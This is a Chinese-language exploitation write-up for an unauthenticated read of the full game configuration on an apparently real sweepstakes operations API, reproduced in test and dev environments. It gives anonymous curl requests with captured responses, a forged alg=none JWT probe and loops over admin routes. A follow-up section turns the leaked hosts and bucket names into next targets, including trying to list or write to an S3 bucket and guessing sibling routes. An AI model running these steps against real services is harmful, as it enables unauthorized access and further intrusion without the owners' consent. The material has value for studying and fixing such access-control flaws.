# Sweeps 运营后台 API GET /gamesConfiguration 未授权读取全量游戏配置

> 同一缺陷多环境复现：`api.test.sweeps.<domain>`（79 条 / 41229B，finding 632）与
> `api.dev.sweeps.<domain>`（75 条，finding 633）。判据、请求、成功/失败原因完全一致，换 `<env>` 即可。
> 本条记录按"单条 GET 路由被置于认证中间件之前"的挂载顺序缺陷定性。

## 前提
- 无需账号、Cookie 或 Token（完全匿名）。
- 能直连目标 443；本机若设了 HTTP 代理，务必加 `--noproxy '*'`，否则可能落到不同边缘/代理回包导致误判。
- 目标为运营后端独立子域（形如 `api.<env>.sweeps.<domain>`），该环境自身即可访问，无需绕过前端。
- 已确认存在缺陷的环境：`test`、`dev`。生产环境未验证，不要臆断。

## 一、主判据
```bash
# <env> 取 test 或 dev
curl -sk --noproxy '*' -D headers.txt -o gc.json -w '\nHTTP %{http_code} %{size_download}B\n' \
  'https://api.<env>.sweeps.<主域>/gamesConfiguration'

head -20 headers.txt
python3 - <<'PY'
import json
d = json.load(open('gc.json'))
print('count =', len(d))
print(d[0])
PY
```

实测回显 A（test，2026-11-10，同一路径复测两次一致）：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 41229
x-powered-by: Express
vary: Origin, Accept-Encoding
access-control-allow-credentials: true
etag: W/"a10d-IliPDfb5HDtRuOMiKJie+GKbhio"
```
body 为 JSON 数组，`len = 79`，首条：
```json
{"gameId":"01943e40-...","gameCode":"dc-rock-paper-scissors","gameName":"rockpaperscissors",
 "createdAt":"2025-01-07T02:39:59.474Z","lastModifiedAt":"...",
 "metadata":{"event":"rock_paper_scissors","search":["Rock","Paper","Scissors"],"vendor":"rpn",
             "gameUrl":"https://dc-rock-paper-scissors.test.<domain>",
             "imageUrl":"https://<public-assets-bucket>.s3.us-east-1.amazonaws.com/gametiles/portrait_rockpaperscissors.png",
             "orientation":"landscape"},
 "deletedAt":null,"developerContract":"rpn"}
```

实测回显 B（dev，2026-11-10 ~03:05 CST，python3 urllib/curl 匿名直连）：
```
GET /gamesConfiguration HTTP/1.1
Host: api.dev.sweeps.<domain>
User-Agent: Mozilla/5.0
（无 Authorization / X-User-ID / X-Version-ID）

HTTP/1.1 200
→ JSON 数组 75 条：gameCode、gameUrl=https://*<env>.rubygames.tech*、bet / 限额等字段
```
📌 条数与 content-length 随环境与运营数据变动（test 41229B/79 条、dev 75 条），不要把字节数写死成判据，
用「200 + JSON 数组 + 字段 gameCode/metadata 存在」判断。原始回显落盘示例：
`data/tasks/36/i20603/gamesConfiguration_200.json`、`fuzz_routes.json`。

## 二、证明「不是缓存、不是白名单 token」
```bash
# 伪造 alg=none 的垃圾 JWT
curl -sk --noproxy '*' -H 'Authorization: Bearer eyJhbGciOiJub25lIn0.e30.' \
  -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n' \
  'https://api.<env>.sweeps.<主域>/gamesConfiguration'
```
test 环境实测仍是 `200 / 同字节数 / 同内容` → 服务端根本不解析该请求的认证信息，排除"某个有效
token 命中缓存"的解释。

## 三、阴性对照（定性关键，必须做）
```bash
# ① 同后端其它运营读路由：应 401
for p in /users /userCount /roles /userTiers /purchasePacks /jackpots/config \
         /accountsAdjustmentTypes /dailyWheelConfigs /userRewardData \
         /attributionCodeList /paytables/paytableNames /bets /promos /payments \
         /cashOuts /roleAssignments; do
  printf '%-26s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n' \
    "https://api.<env>.sweeps.<主域>$p"
done

# ② 带 uid 的资源型路由：应 401
curl -sk --noproxy '*' -o - -w '\nHTTP %{http_code}\n' \
  'https://api.<env>.sweeps.<主域>/users/<firebase_uid>/permissions'

# ③ 写方法：应 401（或带合法 ID token 时 400 user not found）
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  -w '\nHTTP %{http_code}\n' 'https://api.<env>.sweeps.<主域>/gamesConfiguration'
```
实测：
- test：16+ 条读路由（本靶共清点 35 条）全部 `401 / 34B {"message":"invalid access token"}`；
  `POST /gamesConfiguration` 无 token → `401` 同报文；`PUT/DELETE /gamesConfiguration/{uuid}` 同构。
- dev：`GET /users/<uid>/permissions` 无 token → `401 {"message":"invalid access token"}`；
  `POST /gamesConfiguration` 带合法 Firebase token 但后端无该用户记录 → `400 {"message":"user not found"}`
  （说明该路由正常链路会校验身份与后端记录，GET 是漏挂）。

结论口径：**这是 `/gamesConfiguration` 这一条 GET 路由被置于认证中间件之前**，不是整站无鉴权；
若对照组也返回 200，则属整站无鉴权，不能套用本条的"挂载顺序错误"结论。

## 四、把泄露面转成下一步资产
```bash
python3 - <<'PY'
import json
d = json.load(open('gc.json'))
urls, buckets, contracts, codes = set(), set(), set(), set()
for g in d:
    m = g.get('metadata') or {}
    for k in ('gameUrl', 'imageUrl'):
        if m.get(k): urls.add(m[k])
    contracts.add(g.get('developerContract'))
    codes.add(g.get('gameCode'))
print('gameCodes  =', len(codes))
print('contracts  =', sorted(x for x in contracts if x))
for u in sorted(urls): print(u)
PY
```
产出：全部内部前端宿主（`<game>.test.<domain>`、`<game>.dev.<domain>`、`...sweeps.<domain>`、带
`?subgame=` 的营销页）、公共素材桶名（S3，`gametiles/`、`gameurl/` 前缀）、`event/vendor/cohort`
实验标识。
后续优先顺序：① 对导出的内部 test/dev 宿主做指纹与未授权面枚举（非生产环境通常鉴权更松）；
② 试公共素材桶列举/写入（用对象存储未授权判据，注意 SPA 回落假阳性）；③ 拿 `developerContract`
与 gameCode 去猜同族后端路由。

## 五、失败时的常见原因
- 走 HTTP 代理：返回 403/空白/其他环境数据 → 加 `--noproxy '*'`。
- 用了错环境：已确认 `api.test.*` 与 `api.dev.*` 命中；`api.production.*` 同路径可能 401 或 404，
  别把 404 当证否。
- 路径带尾斜杠或前缀：`/gamesConfiguration/` → 可能 404；按源码/前端请求原文精确匹配。
- 只看 200 不看 body：SPA 兜底或网关也会 200 返回 HTML，必须校验 `content-type` 与 JSON 结构
  （数组 + `gameCode` 字段）。
- 声称"整站无鉴权"：没做第三节阴性对照的结论不可信。
